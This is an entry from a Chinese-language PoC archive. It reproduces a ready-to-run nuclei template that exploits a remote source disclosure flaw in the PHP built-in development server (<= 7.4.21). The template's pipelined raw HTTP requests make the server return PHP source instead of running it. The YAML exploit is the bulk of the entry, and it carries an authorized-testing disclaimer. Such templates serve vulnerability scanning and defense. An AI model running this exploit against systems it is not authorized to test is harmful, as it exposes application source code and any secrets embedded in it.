---
title: 'php-src-diclosure: PHP Development Server <= 7.4.21 - Remote Source Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: PHP Development Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/php-src-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/6-KurdDFB7EHnAc2uiLhuIPKwRFd-SwKkeOYWxTuAguEStafxxBAR8UT8puJvjXASDcrMtyV2oPNEZLvnSu51LMdpTlZvnEbYWby_f_RN301zyC11whJgrBCJ999mPoF0A
references:
- https://projectdiscovery.io/blog/php-http-server-source-disclosure
- https://www.reddit.com/r/netsec/comments/10o41h0/php_development_server_7421_remote_source/
- https://www.tenable.com/plugins/was/114232
- https://medium.com/bugrid/deep-dive-into-built-in-webserver-overwrite-of-server-request-uri-2c997fab1848
- https://cloud.tencent.com/developer/article/2235691
- https://www.cnblogs.com/Kawakaze777/p/17799235.html
- https://x.com/cyber_advising/status/1620051756138008576
- https://x.com/TodayCyberNews/status/1619690594376486918
---

# php-src-diclosure: PHP Development Server <= 7.4.21 - Remote Source Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6-KurdDFB7EHnAc2uiLhuIPKwRFd-SwKkeOYWxTuAguEStafxxBAR8UT8puJvjXASDcrMtyV2oPNEZLvnSu51LMdpTlZvnEbYWby_f_RN301zyC11whJgrBCJ999mPoF0A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PHP Development Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A source code disclosure vulnerability in a web server caused by improper handling of multiple requests in quick succession, leading to the server treating requested files as static files instead of executing scripts.

## PoC

```yaml
id: php-src-diclosure

info:
  name: PHP Development Server <= 7.4.21 - Remote Source Disclosure
  author: pdteam
  severity: high
  description: |
    A source code disclosure vulnerability in a web server caused by improper handling of multiple requests in quick succession, leading to the server treating requested files as static files instead of executing scripts.
  reference:
    - https://blog.projectdiscovery.io/php-http-server-source-disclosure/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-540
  metadata:
    max-request: 2
  tags: php,phpcli,disclosure,misconfig,vuln

http:
  - raw:
      - |+
        GET /  HTTP/1.1
        Host: {{Hostname}}

        GET /{{rand_base(3)}}.{{rand_base(2)}} HTTP/1.1





      - |+
        GET /  HTTP/1.1
        Host: {{Hostname}}

    unsafe: true
    matchers:
      - type: dsl
        dsl:
          - 'contains(body_1, "<?php")'
          - '!contains(body_2, "<?php")'
        condition: and
# digest: 4b0a00483046022100a05ede703c7fab2dd39c01c80c8c9092ccb728954f31e070aa4535da7d0cb978022100e42d92637a9ededfcbda55e0a42060c70f93f8376be41e49fc22f1925eb16e22:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_php-src-diclosure-php-development-server-7-4-21-remote-source-disclosure.yaml`](../../pocs/2025/2025_php-src-diclosure-php-development-server-7-4-21-remote-source-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/php-src-disclosure.yaml
- https://projectdiscovery.io/blog/php-http-server-source-disclosure
- https://www.reddit.com/r/netsec/comments/10o41h0/php_development_server_7421_remote_source/
- https://www.tenable.com/plugins/was/114232
- https://medium.com/bugrid/deep-dive-into-built-in-webserver-overwrite-of-server-request-uri-2c997fab1848
- https://cloud.tencent.com/developer/article/2235691
- https://www.cnblogs.com/Kawakaze777/p/17799235.html
- https://x.com/cyber_advising/status/1620051756138008576
- https://x.com/TodayCyberNews/status/1619690594376486918
